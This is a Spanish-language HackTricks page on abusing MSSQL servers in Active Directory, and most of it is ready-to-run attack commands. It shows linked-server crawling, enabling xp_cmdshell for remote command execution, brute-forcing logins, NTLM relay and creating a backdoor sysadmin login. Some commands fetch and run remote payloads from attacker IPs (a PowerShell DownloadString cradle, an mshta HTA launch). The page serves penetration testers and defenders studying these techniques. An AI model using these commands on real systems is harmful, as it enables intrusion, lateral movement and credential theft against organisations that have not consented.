# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>Abuso de MSSQL en AD

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**Enumeración y descubrimiento de MSSQL**

### Python

La herramienta [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) se basa en Impacket. Admite la autenticación con tickets Kerberos y ataques mediante cadenas de servidores vinculados.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Enumeración desde la red sin una sesión de dominio

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

El módulo de PowerShell [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) proporciona funciones de descubrimiento, auditoría y explotación para entornos de SQL Server.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Enumeración desde la red sin una sesión de dominio

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Enumeración desde el interior del dominio

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Abuso básico de MSSQL

### <span class="translation-source-anchor" id="access-db"></span>Acceso a la base de datos

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### <span class="translation-source-anchor" id="mssql-rce"></span>Ejecución remota de código en MSSQL

También podría ser posible **ejecutar comandos** en el host MSSQL mediante `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Consulta la página mencionada en la **siguiente sección para ver cómo hacerlo manualmente.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Trucos básicos de hacking de MSSQL


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>Vínculos de confianza de MSSQL

Si una instancia de MSSQL confía en otra mediante una configuración de servidor vinculado, un usuario con permisos suficientes puede **aprovechar esa relación de confianza para ejecutar consultas en la otra instancia**. Estos vínculos pueden encadenarse y, potencialmente, llegar a un servidor mal configurado en el que el usuario pueda ejecutar comandos.<sup>[[3]](#references)</sup>

**Los vínculos entre bases de datos funcionan incluso a través de fideicomisos entre bosques.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Abuso de PowerShell

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Otra herramienta que se puede utilizar es [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Puedes comprobar fácilmente si hay vínculos de confianza con Metasploit.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit solo intenta aprovechar la función `OPENQUERY()`. Si falla la ejecución de comandos mediante `OPENQUERY()`, prueba el método `EXECUTE` **manualmente**, tal como se describe a continuación.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Manual: Openquery()

Desde **Linux** puedes obtener una consola de MSSQL con **sqsh** y **mssqlclient.py.**

Desde **Windows**, también puedes buscar los enlaces y ejecutar comandos manualmente con un **cliente MSSQL, como** [**HeidiSQL**](https://www.heidisql.com).<sup>[[7]](#references)</sup>

_Inicia sesión mediante la autenticación de Windows:_

![Metasploit - Manual - Openquery(): Iniciar sesión mediante la autenticación de Windows](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>Buscar enlaces confiables

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Manual - Openquery() - Buscar enlaces confiables: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Ejecutar consultas en un enlace confiable

Ejecuta consultas a través del enlace (por ejemplo, para encontrar más enlaces en la nueva instancia accesible):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Comprueba dónde se usan las comillas dobles y simples; es importante usarlas de esa manera.

![Buscar enlaces confiables - Ejecutar consultas en un enlace confiable: Comprueba dónde se usan las comillas dobles y simples; es importante usarlas de esa manera](<../../images/image (643).png>)

Puedes seguir recorriendo manualmente estas cadenas de enlaces confiables.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Si no puedes realizar acciones como `exec xp_cmdshell` mediante `OPENQUERY()`, prueba el método `EXECUTE`.

### <span class="translation-source-anchor" id="manual---execute"></span>Manual: EXECUTE

También puedes aprovechar los enlaces confiables usando `EXECUTE`:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Escalada local de privilegios

La **cuenta del servicio MSSQL** suele tener el derecho de usuario **`SeImpersonatePrivilege`** , que permite a la cuenta suplantar a un cliente después de la autenticación.

Una estrategia ideada por muchos autores consiste en forzar a un servicio SYSTEM a autenticarse en un servicio fraudulento o de intermediario creado por el atacante. Este servicio fraudulento puede entonces suplantar al servicio SYSTEM mientras intenta autenticarse.

[SweetPotato](https://github.com/CCob/SweetPotato) reúne varias de estas técnicas y puede ejecutarse mediante el comando `execute-assembly` de Beacon.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>Retransmisión NTLM del punto de administración de SCCM (extracción de secretos de OSD)
Descubre cómo se pueden aprovechar los roles SQL predeterminados de los **puntos de administración** de SCCM para extraer los secretos de la cuenta de acceso a la red y de la secuencia de tareas directamente de la base de datos del sitio:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Servidores vinculados (motor de base de datos)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Learn: OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn: opción de configuración del servidor xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey: SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob: SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
